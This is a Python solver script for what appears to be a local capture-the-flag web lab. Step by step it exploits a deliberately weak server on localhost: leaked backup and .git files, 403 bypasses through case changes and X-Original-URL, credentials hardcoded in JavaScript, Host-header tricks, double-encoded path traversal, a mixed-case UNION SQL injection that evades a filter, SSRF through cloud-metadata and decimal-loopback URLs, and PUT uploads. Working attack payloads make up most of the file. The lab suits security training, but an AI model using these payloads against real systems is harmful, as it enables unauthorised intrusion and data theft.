#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
root-404 全打法验证脚本（纯标准库 urllib）

用法：先 python3 server.py，再 python3 probe.py
每个 STEP 都打印真实 HTTP 状态码与响应片段；反向判据（该失败的失败）也一并验证。
"""

from __future__ import annotations

import json
import re
import urllib.error
import urllib.parse
import urllib.request

BASE_URL = "http://127.0.0.1:8767"
fragments: dict[str, str] = {}


def request(method: str, path: str, headers: dict | None = None, data: str = ""):
    body = data.encode("utf-8") if data else None
    req = urllib.request.Request(BASE_URL + path, data=body, headers=headers or {}, method=method)
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, resp.read().decode("utf-8", "replace"), dict(resp.headers)
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace"), dict(exc.headers)


def hget(headers: dict, name: str) -> str:
    for key, value in headers.items():
        if key.lower() == name.lower():
            return value
    return ""


def show(step: str, label: str, status: int, body: str, limit: int = 130) -> None:
    snippet = " ".join(body.split())[:limit]
    print(f"[STEP {step}] {label} -> HTTP {status} | {snippet}")


def check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError("[FAIL] " + message)


def grab(pattern: str, text: str) -> str:
    match = re.search(pattern, text)
    if not match:
        raise AssertionError(f"[FAIL] regex did not match: {pattern}")
    return match.group(1)


def main() -> None:
    print("=" * 78)
    print("root-404 · 零线索站点全打法验证（根路径只有 404）")
    print("=" * 78)

    # 0 —— 基线：根路径确实 404，只泄露一个版本指纹
    status, body, headers = request("GET", "/")
    show("0", "GET /", status, body)
    print(f"          Server: {hget(headers, 'Server')} | X-Ghost-Build: {hget(headers, 'X-Ghost-Build')}")
    check(status == 404, "root should be 404")
    check("Ghost" in hget(headers, "Server"), "fingerprint header missing")

    # 1 —— robots.txt：最便宜的地图
    status, body, _ = request("GET", "/robots.txt")
    show("1", "GET /robots.txt", status, body, 200)
    disallow = re.findall(r"Disallow: (\S+)", body)
    check(status == 200 and "/backup/" in disallow, "robots.txt does not expose /backup/")
    print(f"          拿到目录线索: {disallow}")

    # 2 —— 备份文件泄露
    status, body, _ = request("GET", "/backup/app.py.bak")
    show("2", "GET /backup/app.py.bak", status, body, 180)
    fragments["p1"] = grab(r'FLAG_PART_1 = "([^"]+)"', body)
    print(f"          顺手捡到: ADMIN_TOKEN={grab(r'ADMIN_TOKEN = \"([^\"]+)\"', body)}")
    check(status == 200, "backup file missing")

    # 3 —— .git 目录泄露
    status, body, _ = request("GET", "/.git/config")
    show("3", "GET /.git/config", status, body, 180)
    fragments["p2"] = grab(r"FLAG_PART_2 = (\S+)", body)
    st_head, body_head, _ = request("GET", "/.git/HEAD")
    check(st_head == 200 and "refs/heads/main" in body_head, ".git/HEAD missing")

    # 4 —— 目录爆破：状态码差异就是地图
    print("[STEP 4] 目录爆破（同一批字典，看状态码差异）")
    wordlist = ["/index.php", "/admin/", "/console/", "/api/search", "/uploads/",
                "/static/app.js", "/.git/HEAD", "/backup/"]
    seen: dict[str, int] = {}
    for path in wordlist:
        st, _, _ = request("GET", path)
        seen[path] = st
        print(f"          {st}  {path}")
    check(seen["/console/"] == 200 and seen["/admin/"] == 403 and seen["/index.php"] == 404,
          "status code oracle broken")

    # 5 —— 403 绕过：大小写 / 编码 / 双斜杠 / 头重写
    status, _, _ = request("GET", "/admin/")
    show("5a", "GET /admin/ (baseline)", status, "")
    check(status == 403, "plain /admin/ should be 403")
    status, body, _ = request("GET", "/ADMIN/")
    show("5b", "GET /ADMIN/ (case variant)", status, body)
    fragments["p3"] = grab(r'data-part="p3">([^<]+)', body)
    check(status == 200, "case bypass failed")
    status, body, _ = request("GET", "/admin/", {"X-Original-URL": "/admin"})
    show("5c", "GET /admin/ + X-Original-URL", status, body)
    check(status == 200 and fragments["p3"] in body, "header bypass failed")
    status, body, _ = request("GET", "/admin/", {"Cookie": "ghost_session=ok"})
    show("5d", "GET /admin/ + session cookie", status, body)
    check(status == 200, "cookie bypass failed")

    # 6 —— 前端 JS 硬编码凭据 → 登录接口交叉验证
    status, body, _ = request("GET", "/static/app.js")
    show("6a", "GET /static/app.js", status, body, 200)
    user = grab(r'const ADMIN_USER = "([^"]+)"', body)
    pwd = grab(r'const ADMIN_PASS = "([^"]+)"', body)
    login = urllib.parse.urlencode({"username": user, "password": pwd})
    status, body, headers = request("POST", "/console/login", data=login)
    show("6b", f"POST /console/login ({user}:{pwd})", status, body)
    result = json.loads(body)
    check(status == 200 and result.get("fragment") == fragments["p3"], "credential login failed")
    check("ghost_session=ok" in hget(headers, "Set-Cookie"), "session cookie missing")

    # 7 —— Host 头：同一个 / 在另一个 vhost 下是 200
    status, body, _ = request("GET", "/", {"Host": "ghost.internal.lab"})
    show("7a", "GET / + Host: ghost.internal.lab", status, body)
    fragments["p4"] = grab(r'data-part="p4">([^<]+)', body)
    check(status == 200, "vhost route failed")
    status, _, _ = request("GET", "/")
    check(status == 404, "default host root must stay 404")

    # 8 —— 报错页泄露绝对路径
    status, body, _ = request("GET", "/debug?x=1")
    show("8", "GET /debug?x=1", status, body, 220)
    check(status == 500 and "secret" in body, "debug info leak missing")
    print(f"          泄露的目录: {grab(r'live in (\S+)', body)}")

    # 9 —— 路径穿越：一次解码被剥离，双重解码 / 双写 ../ 绕过
    cases = [
        ("../../secret/part5.txt", "plain ../"),
        ("%2e%2e%2f%2e%2e%2fsecret%2fpart5.txt", "single url-encode"),
        ("%252e%252e%252f%252e%252e%252fsecret%252fpart5.txt", "double url-encode"),
        ("....//....//secret/part5.txt", "double-dot double-slash"),
    ]
    for name, label in cases:
        status, body, _ = request("GET", "/files?name=" + name)
        show("9", f"GET /files?name={name} ({label})", status, body, 60)
        if status == 200:
            fragments["p5"] = body.strip()
    check(fragments.get("p5") == "bl1nd_", "double-decode traversal failed")

    # 10 —— SQL 注入：小写 union 被拦，大小写混写绕过
    status, body, _ = request("GET", "/api/search?" + urllib.parse.urlencode({"q": "system"}))
    show("10a", "GET /api/search?q=system", status, body)
    check(json.loads(body)["rows"] == ["system healthy"], "baseline query failed")
    status, body, _ = request("GET", "/api/search?" + urllib.parse.urlencode({"q": "x' union select 'X' -- "}))
    show("10b", "GET /api/search (lowercase union)", status, body)
    check(status == 400, "lowercase union should be blocked")
    payload = "x' uNiOn SeLeCt '" + "1n_" + "' -- "
    status, body, _ = request("GET", "/api/search?" + urllib.parse.urlencode({"q": payload}))
    show("10c", "GET /api/search (mixed-case bypass)", status, body)
    fragments["p6"] = json.loads(body)["rows"][0]
    check(status == 200 and fragments["p6"] == "1n_", "SQLi bypass failed")

    # 11 —— SSRF：云元数据被拦，十进制回环地址绕过
    status, _, _ = request("GET", "/internal/meta")
    show("11a", "GET /internal/meta (direct)", status, "")
    check(status == 403, "internal endpoint must reject direct access")
    meta = "http://169.254.169.254/latest/meta-data/"
    status, body, _ = request("GET", "/api/fetch?" + urllib.parse.urlencode({"url": meta}))
    show("11b", "GET /api/fetch?url=<cloud metadata>", status, body)
    check(status == 200 and "loopback" in body, "cloud metadata branch failed")
    decimal = "http://2130706433:8767/"
    status, body, _ = request("GET", "/api/fetch?" + urllib.parse.urlencode({"url": decimal}))
    show("11c", "GET /api/fetch?url=<decimal loopback>", status, body)
    fragments["p8"] = json.loads(body)["part8"]
    check(status == 200 and fragments["p8"] == "s1ght", "SSRF bypass failed")

    # 12 —— HTTP 方法：OPTIONS 暴露 PUT，写入后读回
    status, body, headers = request("OPTIONS", "/uploads")
    show("12a", "OPTIONS /uploads", status, body)
    print(f"          Allow: {hget(headers, 'Allow')}")
    check("PUT" in hget(headers, "Allow"), "OPTIONS does not expose PUT")
    status, body, _ = request("PUT", "/uploads/reveal", data="anything")
    show("12b", "PUT /uploads/reveal", status, body)
    check(status == 201, "PUT failed")
    status, body, _ = request("GET", "/uploads/reveal")
    show("12c", "GET /uploads/reveal", status, body)
    fragments["p7"] = body.strip()
    check(fragments["p7"] == "pl41n_", "PUT-then-GET failed")

    # 13 —— 汇总：八段碎片交给服务端校验
    print("\n[STEP 13] 汇总八段 flag 并提交校验")
    names = ["robots→备份", ".git", "403 绕过", "Host 虚拟主机", "双重编码穿越",
             "SQLi 混写", "PUT 写文件", "SSRF 十进制 IP"]
    for i, name in enumerate(names, 1):
        print(f"          p{i} = {fragments[f'p{i}']:<8} <- {name}")
    joined = "-".join(fragments[f"p{i}"] for i in range(1, 9))
    status, body, _ = request("GET", "/flag?" + urllib.parse.urlencode({"parts": joined}))
    show("13", "GET /flag?parts=<8 fragments>", status, body, 80)
    flag = body.strip()
    check(status == 200 and flag.startswith("flag{"), "final flag validation failed")
    print(f"\n[+] FLAG: {flag}")
    print("[+] 13 组验证全部通过：根 404 不等于没有入口。")


if __name__ == "__main__":
    main()
